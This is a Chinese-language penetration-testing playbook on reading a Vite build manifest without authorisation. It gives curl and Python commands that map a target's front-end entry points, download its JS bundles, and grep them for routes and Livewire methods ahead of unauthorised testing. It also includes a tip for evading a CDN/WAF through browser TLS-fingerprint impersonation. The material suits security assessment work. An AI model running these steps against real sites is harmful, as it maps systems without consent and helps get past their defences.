# Vite 生产构建清单 /build/manifest.json 未授权读取 → 前端入口与功能模块全量泄露

## 适用场景 / 前置
- 目标为 Vite 打包的生产前端（常见于 Laravel + Livewire / Vue / React 后台）。
- 构建时启用了 `build.manifest`（Vite 3+ 默认输出到 `dist/.vite/manifest.json`，部分项目拷贝/改名为 `public/build/manifest.json`）。
- 静态资源目录可匿名访问，且未对该文件做目录/后缀拦截。
- 零凭据：不需要 Cookie、Token、CSRF，也不需要登录。

## 1) 判定（一条命令）
```bash
T=https://<TARGET_HOST>
curl -sS --noproxy '*' -D - "$T/build/manifest.json" -o mf.json | head -20
python3 - <<'PY'
import json
d=json.load(open("mf.json"))
print(len(d), "entries")
for k,v in list(d.items())[:20]:
    print(k, "->", v.get("file"), "isEntry=", v.get("isEntry"))
PY
```
成立判据（三条同时满足）：
1. HTTP 200，`content-type: application/json`；
2. body 能被 `json.loads` 解析为对象，条目数 > 3；
3. key 为源码路径（`resources/js/backend.js`、`resources/js/pages/xxx.js`、`src/...`），
   value 含 `file: assets/xxx-<hash>.js`（部分还有 `imports`/`css`/`isEntry`/`src`）。

> 关键：SPA 常对任意路径返回 200 + index.html。**必须校验 content-type 与 JSON 可解析性**，
> 否则会把 fallback 页面误判成泄露。

## 2) 清单本身就是功能地图
条目名/源码路径直接暴露产品结构，例如：
```
resources/js/backend.js                      -> 管理后台入口
resources/js/login.js                        -> 登录页
resources/js/pages/lead-dni-recovery.js      -> DNI/证件找回流程
selfEnrollmentBundle / testScreenBundle / uploadBundle
logs-monitoring                              -> 日志监控页
```
据此无须目录爆破即可定位后台、证件上传、人脸/测试页等敏感入口。

## 3) 按清单下载 hashed bundle（实际前缀需校正）
清单里的 `file` 通常是相对 `assets/` 的路径，而线上可能发布在 `/build/js/` 或 `/assets/`。
用候选前缀逐个试，命中 200 即停：
```bash
for f in $(python3 -c 'import json;d=json.load(open("mf.json"));print(" ".join(v["file"] for v in d.values() if v.get("file")))'); do
  for p in "/build/$f" "/build/js/$(basename $f)" "/$f" "/assets/$(basename $f)"; do
    code=$(curl -sS --noproxy '*' -o /dev/null -w '%{http_code}' "$T$p")
    [ "$code" = 200 ] && echo "200 $p" && break
  done
done
```

## 4) 从 bundle 还原可利用面
```bash
grep -oE '"/[A-Za-z0-9_./-]{2,80}"' *.js | sort -u | head -100   # 路由 / API
grep -oE '\$wire\.[A-Za-z0-9_]+' *.js | sort -u                 # Livewire 组件方法名
grep -oE 'fetch\(|axios\.(get|post)|Livewire\.(find|all)' *.js | sort -u
```
实际案例：`pages/lead-dni-recovery.js` 内含
`$wire.validateDni(imageDataUrl)`、`$wire.nextStep()` —— 直接给出未公开的 Livewire
组件方法（证件图校验、流程推进），可据此定位 `/livewire/update` 的组件调用参数做后续未授权测试。

## 5) 输出物
- 全量入口清单（源码路径 + hashed 文件 + isEntry）
- 每个入口 bundle 的 URL（可匿名下载）
- 路由/API/组件方法名清单 —— 后续鉴权测试的输入

## 失败常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 200 但 body 是 `<!doctype html>` | SPA fallback，不是真清单；判 content-type + JSON 解析 |
| 404 | 未启用 build.manifest，或发布路径不同；试 `/manifest.json`、`/build/.vite/manifest.json`、`/dist/manifest.json`、`/public/build/manifest.json` |
| 403 / 连接重置 | CDN/WAF（Akamai/F5）拦截；换浏览器 TLS 指纹（curl_cffi impersonate=chrome）或补全 Chrome 头 |
| 走代理后假 200 | 必须 `--noproxy '*'` 直连目标 |
| bundle 下载 404 | 前缀猜错；从入口 HTML 的 `<script type="module" src="...">` 反推发布前缀 |

## 定级说明
单独的 manifest.json 只是低危信息泄露（不直接给数据），但价值在于：
把黑盒爆破变成白盒式入口枚举，显著缩短后台/上传/证件流程的攻击面测绘成本；
若清单里出现 `backend.js`、`upload`、`admin` 类入口，应优先逐个下载做鉴权测试。